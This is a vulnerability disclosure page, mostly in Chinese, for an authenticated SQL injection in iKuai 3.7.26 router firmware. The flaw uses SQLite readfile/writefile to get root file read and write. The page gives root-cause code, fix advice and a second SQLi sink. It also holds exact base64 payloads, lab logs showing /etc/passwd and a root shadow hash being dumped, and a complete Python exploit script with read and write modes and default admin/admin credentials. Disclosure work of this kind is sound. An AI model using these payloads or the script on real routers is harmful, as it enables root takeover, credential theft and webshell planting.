# iKuai 3.7.26 — ik_warning base64 SQL injection with file I/O (CAN-2026-2044112)

**MITRE CAN:** CAN-2026-2044112
**Evidence date:** 2026-12-12 (mirror)  
**Status:** CVE ID requested via MITRE CNA-LR; this page is the durable evidence mirror.  
**Contact:** waterhunter2000@gmail.com

---

## Finding writeup

```
# iKuai 3.7.26 告警配置 base64 参数 → SQL 注入 → root 任意文件读写（CWE-89）

- **产品**：iKuai 路由系统（iKuai8）x86_64
- **版本**：3.7.26 Build202609111743
- **入口**：`POST /Action/call {"func_name":"ik_warning","action":"add","param":{"total":"1","miss1":"<base64>"}}`（认证后）
- **类型**：SQL 注入（SQLite `writefile()/readfile()` fileio 扩展）→ **root 任意文件读 + 任意文件写**
- **CWE-89**；CVSS 3.1：**7.2**（AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H）
- **发现日期**：2026-11-19 深夜
- **与 finding01/02 完全独立**（不同 func、不同 sink、不同根因）

---

## 1. 根因链

`/usr/ikuai/function/ik_warning` 的 `add()`：

```bash
add()
{
        del
        if [ -z "$total" ];then exit; fi
        for i in `seq $total`; do
                miss="miss$i"
                config=$(eval echo \$$miss)
                if [ -n "$config" ];then
                    config=$(echo "$config"|base64 -d)        # ← base64 解码：框架字符黑名单被整体绕过
                    local ${config//&&/ }                     # ← 解码文本按 && 切分赋值给 shell 变量
                    sqlite3 $IK_DB_CONFIG "insert into warning(id,event,interval,type,value,url) values($id,'$event',${interval:-300},'${type:-null}',${value:-0},'$url')"
                       #     ↑ $id 无引号直拼 SQL，SQLite 会解析解码后的完整字符集
                fi
        done
        $IK_DIR_SCRIPT/utils/ik_warning.sh init >/dev/null 2>&1 &
        exit
}
```

三个要素叠加：
1. 参数 `miss1` 是 base64 → **原始值只有 `[A-Za-z0-9+/=]`，框架字符黑名单（`$ ; | & ' " 空格 \n \r \ 反引号` 全拦）完全失效**
2. 解码后的文本里可以有任何字符（引号/空格/`$()` 随意），变量 `id/event/...` 由攻击者定义
3. `$id` **不带引号**进入 SQL 语句 → SQL 上下文会解析解码后的内容 → 注入成立；且是 `INSERT ... VALUES()`，**无论表是否为空都无条件求值**

iKuai 的 sqlite3 CLI 带 fileio 扩展（`readfile()/writefile()`）→ SQLi 直接升格为 **root 任意文件读写**。

## 2. 关键认知（防误判记录）

- `local ${config//&&/ }` 本身**不是**命令注入：扩展结果不会被二次解析（与 Linksys `syscfg set wl0_ssid $WL0_SSID` 同一教训），`x=$(cmd)` 作为变量**值**只是字面文本。真正能执行的是 **SQL 上下文里的 `writefile/readfile`**。
- 由此推导：脚本里所有"base64 解码 → local → 变量进 SQL"的函数（ik_warning / 及同族 dprotos 规则导入等）都应按 SQLi 审计，而不是按命令注入审计。

## 3. 运行时实证（2026-11-19 23:2x CST，本地 QEMU 靶机）

marker：`rt3_9f41c2.txt`（一次性随机）

| 状态 | 操作 | 观测 |
|---|---|---|
| S0 基线 | GET /rt3_9f41c2.txt | **404** |
| S1 干净 | miss1=base64("id=1&&event=e&&...") | Success，marker **仍 404** |
| S2 读文件 | miss1=base64("id=(SELECT/**/writefile('/usr/ikuai/www/rt3_9f41c2.txt',readfile('/etc/passwd')))&&...") | Success，marker **200 = /etc/passwd 全文** |
| S3 写 /root | miss1=base64("id=(SELECT/**/writefile('/root/pwn_root.txt','ROOT-WRITE-PROOF'))&&...") | Success |
| S4 回读 | writefile('/usr/ikuai/www/rt3_root.txt', readfile('/root/pwn_root.txt')) | marker **200 = "ROOT-WRITE-PROOF"** |
| S5 读 shadow | substr(readfile('/etc/shadow'),1,60) | **200 = root:$1$9.EU8ItY$...**（root 哈希泄露，可离线爆破） |

原始请求/响应逐条见 `evidence_20261119.txt`。

## 4. 影响

- **任意文件读（root）**：/etc/shadow（root 哈希→离线爆破→root shell）、配置库、证书私钥
- **任意文件写（root）**：web 根落 webshell、覆盖 /etc/crontabs、init 脚本、二进制 → **root RCE**
- 触发只需认证后一次 HTTP 调用（默认出厂 admin/admin 等效未授权面）

## 5. 修复建议

1. `add()` 对解码后的键值做白名单校验：只允许 `id/event/interval/type/value/url` 且 `id` 强制整数（`case "$id" in ''|*[!0-9]*) exit;; esac`）
2. 消灭 `"$var"` 直拼 SQL：全部走 `sql_config_insert`（参数化 helper）
3. SQLite 关闭 fileio：编译时不含 `readfile/writefile`，或用 `sqlite3_config` 限制
4. 纵深：对认证会话的 `miss*` 参数做长度+字符白名单

## 6. 同族面（同一修复应覆盖）

- `notice_cycle` 的 `del/up/down/start/edit`：`id in ($id)` / `where id=$id` 无引号直拼（直接 HTTP 参数，需 tab 代替空格，但 `/**/` 也可用）
- `upnpd_ifconf`、`dhcp_server`、`alone_limit`、`camera`、`ac_server` 等多处 `id in ($id)`
- 修复应在框架层统一：数值上下文强制 `case ... *[!0-9]*` 检查

## 7. 文件清单

- `poc_ikuai_sqli_fileio.py` — 纯标准库 PoC（`--read/--write` 两种模式，`--authorized` 守卫）
- `evidence_20261119.txt` — 全部原始请求/响应
- `code_ik_warning.txt` — add() 原文（RAM carve）


## 8. 运行时补充：第二 sink —— `sql_auto_get_filter` FINDS 标识符注入（02:05 实测）

`show` 类 action 的过滤条件由 `sql_auto_get_filter()`（/etc/ikcommon loader 内）构建：

```bash
for i in ${FINDS//,/ } ;do
    like+="${like:+ or }${__tbname}$i like '%$keywords%' $escape"
done
where+="${where:+ and }($like)"
```

`FINDS` 的**每个 token 被拼进 SQL 标识符位**（表名前缀后、无引号）。框架黑名单拦 `; | & ' " $ 空格`，
但拦不住 `) ( = . /` 与 tab，足以构造闭合。

dhcp_server show 差分（纯 HTTP 参数，无编码）：

| FINDS | WHERE 实际语义 | 结果 |
|---|---|---|
| `status`（正常） | `dhcp_server.status like '%zzz%'` | `data:[]` |
| `status)or(1=2)or(1` | `dhcp_server.status)or(1=2)or(1 like ...` | `data:[]`（status=0 → false） |
| `status)or(1=1)or(1` | 同上但 1=1 | `data:[全部行]` ← **注入成立** |

布尔响应精确可控；配合 `exists(SELECT/**/...)` 可做逐字节抽取。与 ik_warning 主 sink 同类，
同一框架级修复（数值白名单 + 参数化）覆盖。
```

## Runtime PoC evidence

```
iKuai 3.7.26 Build202609111743 — ik_warning add() base64 参数 → SQL 注入 → root 任意文件读写
================================================================================
采集：2026-11-19 23:2x-23:4x CST（本地 QEMU 靶机 http://192.168.215.2:19080，admin/admin）
版本核对：system_ver=3.7.26 build_date=202609111743（upgrade show data）

漏洞函数：/usr/ikuai/function/ik_warning  add()  （RAM carve 原文见 code_ik_warning.txt）
  config=$(echo "$config"|base64 -d)
  local ${config//&&/ }
  sqlite3 $IK_DB_CONFIG "insert into warning(id,event,interval,type,value,url) values($id,'$event',...)"

===== 三态差分（marker rt3_9f41c2.txt 一次性随机）=====

--- S0 基线 ---
GET /rt3_9f41c2.txt -> 404

--- S1 干净配置（无注入）---
POST /Action/call {"func_name":"ik_warning","action":"add","param":{"total":"1","miss1":"aWQ9MSYmZXZlbnQ9ZSYmaW50ZXJ2YWw9MSYmdHlwZT10JiZ2YWx1ZT0xJiZ1cmw9dQ=="}}
  -> {"Result":30000,"ErrMsg":"Success","RowId":0}
GET /rt3_9f41c2.txt -> 404          ← 干净解码不产生任何文件

--- S2 注入：读 /etc/passwd ---
miss1 = base64("id=(SELECT/**/writefile('/usr/ikuai/www/rt3_9f41c2.txt',readfile('/etc/passwd')))&&event=e&&interval=1&&type=t&&value=1&&url=u")
POST /Action/call ik_warning/add -> {"Result":30000,"ErrMsg":"Success","RowId":0}
GET /rt3_9f41c2.txt -> 200
  root:x:0:0:root:/root:/etc/setup/rc
  daemon:*:1:1:daemon:/var:/bin/false
  ftp:*:55:55:ftp:/home/ftp:/bin/false
  network:*:101:101:network:/var:/bin/false
  nobody:*:65534:65534:nobody:/var:/bin/false
  sshd:x:0:0:sshd:/root:/etc/setup/rc

--- S3+S4 写 /root 并回读（证明任意路径 root 写）---
miss1 = base64("id=(SELECT/**/writefile('/root/pwn_root.txt','ROOT-WRITE-PROOF'))&&event=e&&...")   -> Success
miss1 = base64("id=(SELECT/**/writefile('/usr/ikuai/www/rt3_root.txt',readfile('/root/pwn_root.txt')))&&event=e&&...") -> Success
GET /rt3_root.txt -> 200 "ROOT-WRITE-PROOF"

--- S5 读 /etc/shadow（root-only 文件，substr 截断 60 字节）---
miss1 = base64("id=(SELECT/**/writefile('/usr/ikuai/www/rt3_sh.txt',substr(readfile('/etc/shadow'),1,60)))&&event=e&&...")
GET /rt3_sh.txt -> 200
  root:$1$9.EU8ItY$z4EfK4vQ.tIaWfa8OR6HS1:17857:0:99999:7:::      ← root 哈希可离线爆破

===== 独立 PoC 脚本复现 =====
python3 poc_ikuai_sqli_fileio.py --target http://192.168.215.2:19080 --mode read --path /etc/passwd
  [1] login: {"ErrMsg":"Success","Result":10000}
  [2] add: {"Result":30000,"ErrMsg":"Success","RowId":0}
  [3] GET /iksql_5fd363.txt:
  root:x:0:0:root:/root:/etc/setup/rc
  ...（同上）

===== 关键点 =====
1. 参数 miss1 原始值是 base64（[A-Za-z0-9+/=]）→ 框架全局字符黑名单（$ ; | & ' " 空格 \n \r \ `）不触发
2. 解码后文本任意字符可用；`local ${config//&&/ }` 将 && 替换为空格后做变量赋值
3. `local` 的赋值扩展结果不会被二次解析 → **命令注入不成立**（与 Linksys 教训一致，防误判）
4. 但 $id 无引号进入 SQL 语句 → **SQLite 解析解码后的完整文本** → SQLi 成立
5. INSERT VALUES 无条件求值（表空也执行）→ writefile()/readfile() 必然运行
6. 影响矩阵：任意文件读（root，含 /etc/shadow）+ 任意文件写（root，任意路径）→ webshell/crontab/init 覆盖 = root RCE

===== 同族面 =====
notice_cycle del/up/down/start/edit（id in ($id) 无引号直拼，直接 HTTP 参数、tab 可代空格、/**/ 注释可用）
upnpd_ifconf / dhcp_server / alone_limit / camera / ac_server 等多处 id in ($id)
框架层修复建议：数值上下文统一 case "$id" in *[!0-9]*) exit ;; esac

===== 补充：第二 sink（sql_auto_get_filter FINDS 标识符注入）运行时差分 =====
（直拼 HTTP 参数，无需 base64；02:0x CST）
A 基线    show {}                                  -> data:[{id:1,status:0,...}]
A2 正常   FINDS="status" KEYWORDS="zzz"            -> data:[]   （status like '%zzz%' 无匹配）
B2 注入   FINDS="status)or(1=2)or(1" KEYWORDS="zzz" -> data:[]   （status=0 → 0 or 1=2 or false → 无行）
B3 注入   FINDS="status)or(1=1)or(1" KEYWORDS="zzz" -> data:[{id:1,...}]  ← **全行返回，布尔逻辑精确可控**
注入点：sql_auto_get_filter() 中 `for i in ${FINDS//,/ }` 把每个 token 拼进 `$i like '%kw%'` 的**标识符位**；
构造 token `status)or(...)or(1` 使前缀 `dhcp_server.` 组成合法列引用后闭合括号。
影响：所有走 sql_auto_get_filter/show 的 func（dhcp_server/notice_cycle/...）均受影响；
与 ik_warning 主 sink 同属一类（CWE-89，同一框架级修复覆盖）。
```

## PoC script

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
iKuai (iKuai8) 3.7.26 - authenticated arbitrary file read/write as root
=======================================================================
ik_warning add(): param miss1 (base64) -> decoded text -> shell vars ->
$id unquoted inside sqlite3 INSERT -> SQL injection ->
sqlite3 readfile()/writefile() -> root arbitrary file read/write.
Write into /usr/ikuai/www to read results back over HTTP.

Chain:
  login -> POST /Action/call {func_name:ik_warning,action:add,
             param:{total:"1", miss1:base64("id=(SELECT/**/writefile('<web>/m.txt', readfile('/etc/passwd')))&&event=e&&interval=1&&type=t&&value=1&&url=u")}}
        -> GET /m.txt

Stdlib only. Authorized testing only.
"""
import argparse
import base64
import hashlib
import http.cookiejar
import ipaddress
import json
import random
import sys
import urllib.error
import urllib.parse
import urllib.request


def is_private(host: str) -> bool:
    if host == "localhost":
        return True
    try:
        ip = ipaddress.ip_address(host)
        return ip.is_private or ip.is_loopback or ip.is_link_local
    except ValueError:
        return host.endswith(".local")


def build_config(mode: str, path: str, arg: str, marker_web: str) -> str:
    """mode=read: read `path`, write into web root `marker_web`.
    mode=write: write literal `arg` to `path`."""
    if mode == "read":
        sql = ("SELECT/**/writefile('/usr/ikuai/www/%s',readfile('%s'))" % (marker_web, path))
    else:
        sql = ("SELECT/**/writefile('%s','%s')" % (path, arg))
    return "id=(%s)&&event=e&&interval=1&&type=t&&value=1&&url=u" % sql


class Client:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(self.jar))
        self.opener.addheaders = [("User-Agent", "iksqli-poc/1.0")]

    def req(self, path, data=None, ctype=None):
        r = urllib.request.Request(self.base + path, data=data)
        if ctype:
            r.add_header("Content-Type", ctype)
        try:
            return self.opener.open(r, timeout=20).read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace")

    def call(self, func, action, param):
        body = json.dumps({"func_name": func, "action": action, "param": param}).encode()
        return self.req("/Action/call", body, "application/json")


def main():
    ap = argparse.ArgumentParser(description="iKuai ik_warning SQLi -> root file read/write")
    ap.add_argument("--target", required=True)
    ap.add_argument("--user", default="admin")
    ap.add_argument("--password", default="admin")
    ap.add_argument("--mode", choices=["read", "write"], default="read")
    ap.add_argument("--path", required=True, help="guest filesystem path (read: source file; write: destination)")
    ap.add_argument("--content", default="ROOT-WRITE-PROOF", help="write mode content")
    ap.add_argument("--authorized", action="store_true")
    args = ap.parse_args()

    host = urllib.parse.urlparse(args.target).hostname or ""
    if not is_private(host) and not args.authorized:
        print("[!] non-private target; pass --authorized only with written permission", file=sys.stderr)
        return 2

    marker = "iksql_%06x.txt" % random.randrange(16 ** 6)
    readback = args.mode == "read"

    if args.mode == "read":
        dest = "/usr/ikuai/www/" + marker
        cfg = build_config("read", args.path, "", marker)
        verify_url = args.target.rstrip("/") + "/" + marker
    else:
        cfg = build_config("write", args.path, args.content, "")
        verify_url = None

    c = Client(args.target)
    login = c.req("/Action/login", json.dumps(
        {"username": args.user,
         "passwd": hashlib.md5(args.password.encode()).hexdigest(),
         "remember": False}).encode(), "application/json")
    print("[1] login:", str(login)[:80])

    miss1 = base64.b64encode(cfg.encode()).decode()
    r = c.call("ik_warning", "add", {"total": "1", "miss1": miss1})
    print("[2] add:", str(r)[:120])

    if readback:
        st = c.req("/" + marker)
        if isinstance(st, tuple):
            print("[3] readback failed:", st)
            return 4
        print("[3] GET /%s:" % marker)
        print(st[:2000])
        return 0 if len(st) > 0 else 5
    else:
        print("[3] write issued for %s (verify with a second 'read' pass or another channel)" % args.path)
        return 0


if __name__ == "__main__":
    sys.exit(main())
```
